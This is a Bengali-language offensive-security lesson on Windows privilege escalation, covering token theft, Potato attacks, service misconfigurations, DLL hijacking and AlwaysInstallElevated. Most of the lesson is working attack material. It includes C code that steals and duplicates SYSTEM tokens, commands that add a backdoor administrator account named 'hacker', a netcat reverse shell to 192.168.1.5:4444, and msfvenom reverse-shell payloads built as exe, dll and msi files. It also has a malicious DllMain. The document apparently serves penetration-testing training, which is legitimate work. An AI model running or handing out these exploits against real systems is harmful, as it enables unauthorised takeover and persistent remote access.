# ক্লাস ০৩: Windows Privilege Escalation — Token, Pipe, Service Abuse 🔺

> **লেভেল:** Elite | **পূর্বশর্ত:** Windows basics, PowerShell, Process concepts

---

## 🎯 এই ক্লাসে যা শিখব

- Windows Token manipulation ও impersonation
- Named Pipe privilege escalation
- Service misconfigurations exploit
- DLL Search Order Hijacking
- AlwaysInstallElevated, Unquoted Service Path
- PrintSpoofer, GodPotato, JuicyPotato (Potato family)

---

## 🪙 Windows Token Architecture

```
SYSTEM (NT AUTHORITY\SYSTEM)
  └── lsass.exe [Token: SYSTEM]
        ↓ creates
      svchost.exe [Token: SYSTEM or NetworkService]
            ↓
          child processes

Token Types:
- Primary Token   → Process-এর main token
- Impersonation Token → Thread-level token (4 levels)
  SECURITY_ANONYMOUS < SECURITY_IDENTIFICATION <
  SECURITY_IMPERSONATION < SECURITY_DELEGATION
```

---

## 🎭 Token Manipulation

### Token কীভাবে Steal করবেন

```c
#include <windows.h>
#include <TlHelp32.h>

BOOL StealToken(DWORD targetPID, LPWSTR newCommand) {
    HANDLE hProcess, hToken, hNewToken;
    STARTUPINFOW si = {sizeof(si)};
    PROCESS_INFORMATION pi;

    // Target process open করুন
    hProcess = OpenProcess(PROCESS_QUERY_INFORMATION,
                           FALSE, targetPID);
    if (!hProcess) {
        printf("[-] OpenProcess failed: %d\n", GetLastError());
        return FALSE;
    }

    // Token open করুন
    if (!OpenProcessToken(hProcess,
            TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY |
            TOKEN_QUERY, &hToken)) {
        printf("[-] OpenProcessToken failed\n");
        CloseHandle(hProcess);
        return FALSE;
    }

    // Token duplicate করুন (Primary token চাই)
    if (!DuplicateTokenEx(hToken,
            TOKEN_ALL_ACCESS, NULL,
            SecurityImpersonation, TokenPrimary, &hNewToken)) {
        printf("[-] DuplicateTokenEx failed\n");
        CloseHandle(hToken);
        CloseHandle(hProcess);
        return FALSE;
    }

    // নতুন token দিয়ে process spawn করুন
    if (CreateProcessWithTokenW(hNewToken, 0,
            NULL, newCommand, 0, NULL, NULL, &si, &pi)) {
        printf("[+] Process created with stolen token! PID: %d\n", pi.dwProcessId);
    }

    CloseHandle(hNewToken);
    CloseHandle(hToken);
    CloseHandle(hProcess);
    return TRUE;
}

// ব্যবহার: lsass.exe বা winlogon.exe এর PID দিন
// StealToken(winlogon_pid, L"cmd.exe");
```

### PowerShell Token Manipulation

```powershell
# Invoke-TokenManipulation (PowerSploit)
Import-Module .\Invoke-TokenManipulation.ps1

# Available tokens দেখুন
Invoke-TokenManipulation -Enumerate

# SYSTEM token ব্যবহার করে command চালান
Invoke-TokenManipulation -CreateProcess "cmd.exe" -Username "NT AUTHORITY\SYSTEM"

# winlogon এর token চুরি করুন
$winlogon_pid = (Get-Process winlogon).Id
Invoke-TokenManipulation -ImpersonateUser -ProcessId $winlogon_pid
```

---

## 🪣 Potato Family Attacks

Potato attacks: SeImpersonatePrivilege + COM object abuse → SYSTEM

### GodPotato (2023 - Latest)

```powershell
# GodPotato - Windows 2012-2022 পর্যন্ত কাজ করে
# SeImpersonatePrivilege থাকলেই যথেষ্ট

# Download
wget https://github.com/BeichenDream/GodPotato/releases/latest/download/GodPotato-NET4.exe

# SYSTEM shell পান
.\GodPotato-NET4.exe -cmd "cmd /c whoami"
.\GodPotato-NET4.exe -cmd "cmd /c net user hacker P@ssw0rd! /add && net localgroup administrators hacker /add"

# Reverse shell
.\GodPotato-NET4.exe -cmd "powershell -enc <base64_reverse_shell>"
```

### PrintSpoofer

```cmd
# Windows 10 / Server 2019
PrintSpoofer.exe -i -c cmd
PrintSpoofer.exe -c "C:\temp\nc.exe 192.168.1.5 4444 -e cmd"
```

---

## 🔧 Service Exploitation

### Unquoted Service Path

```powershell
# Vulnerable service খুঁজুন
wmic service get name,displayname,pathname,startmode |
    findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """

# Example vulnerability:
# Path: C:\Program Files\Vulnerable App\service.exe
# Windows tries: C:\Program.exe → এটা আমরা তৈরি করতে পারি!

# Exploit
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.1.5 LPORT=4444 -f exe > "C:\Program.exe"
sc stop VulnService
sc start VulnService
# → SYSTEM reverse shell পাবেন
```

### Weak Service Binary Permission

```powershell
# Service binary write permission আছে?
# PowerUp দিয়ে check করুন
Import-Module .\PowerUp.ps1
Invoke-AllChecks

# Manual check
accesschk.exe -uwcqv "Everyone" *
accesschk.exe -uwcqv "BUILTIN\Users" *

# Exploit
Write-ServiceBinary -Name VulnSvc -Command "net user hacker P@ss1! /add"
sc stop VulnSvc
sc start VulnSvc
```

### Service Registry Weakness

```powershell
# Registry কি writable?
$acl = Get-Acl "HKLM:\SYSTEM\CurrentControlSet\Services\VulnSvc"
$acl.Access | Where-Object { $_.IdentityReference -like "*Users*" }

# যদি writable হয়:
reg add HKLM\SYSTEM\CurrentControlSet\Services\VulnSvc /v ImagePath /t REG_EXPAND_SZ /d "C:\temp\evil.exe" /f
sc stop VulnSvc
sc start VulnSvc
```

---

## 📂 DLL Search Order Hijacking

Windows DLL খোঁজার ক্রম:

```
1. KnownDLLs registry (bypass করা কঠিন)
2. Application directory        ← আমাদের সুযোগ!
3. System32
4. System (C:\Windows\system)
5. Windows directory (C:\Windows)
6. Current directory
7. PATH environment variable
```

```python
#!/usr/bin/env python3
# Procmon দিয়ে DLL hijacking সুযোগ খুঁজুন

# 1. Procmon filter:
#    Path ends with .dll
#    Result is NAME NOT FOUND
#    Location is user-writable

# 2. Evil DLL তৈরি করুন (msfvenom)
import subprocess
subprocess.run([
    "msfvenom", "-p", "windows/x64/shell_reverse_tcp",
    "LHOST=192.168.1.5", "LPORT=4444",
    "-f", "dll", "-o", "missing_dll.dll"
])

# বা custom DLL:
evil_dll_c = """
#include <windows.h>

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        system("cmd.exe /c net user hacker P@ss1! /add");
        system("cmd.exe /c net localgroup administrators hacker /add");
    }
    return TRUE;
}
"""
print("[*] Compile with: x86_64-w64-mingw32-gcc -shared -o evil.dll evil.c")
```

---

## ⬆️ AlwaysInstallElevated

```powershell
# Check করুন
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# উভয় 1 হলে vulnerable! MSI package SYSTEM-এ চলবে

# Exploit MSI তৈরি করুন
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.1.5 LPORT=4444 -f msi -o evil.msi

# Install করুন (SYSTEM হিসেবে চলবে)
msiexec /quiet /qn /i evil.msi
```

---

## 🔍 Automated PrivEsc

```powershell
# WinPEAS - সবচেয়ে comprehensive
.\winPEASx64.exe

# PowerUp
Import-Module .\PowerUp.ps1
Invoke-AllChecks | Out-File -Encoding ASCII privesc_results.txt

# Seatbelt
.\Seatbelt.exe -group=all > seatbelt_output.txt

# Watson (missing patches)
.\Watson.exe
```

---

## ✅ চেকলিস্ট

- [ ] Token stealing lab সম্পন্ন করেছি
- [ ] GodPotato দিয়ে SYSTEM পেয়েছি
- [ ] Unquoted Service Path খুঁজে exploit করেছি
- [ ] DLL Hijacking lab সম্পন্ন
- [ ] AlwaysInstallElevated test করেছি
- [ ] WinPEAS ব্যবহার করে সব vectors check করেছি
- [ ] Metasploit local_exploit_suggester চালিয়েছি
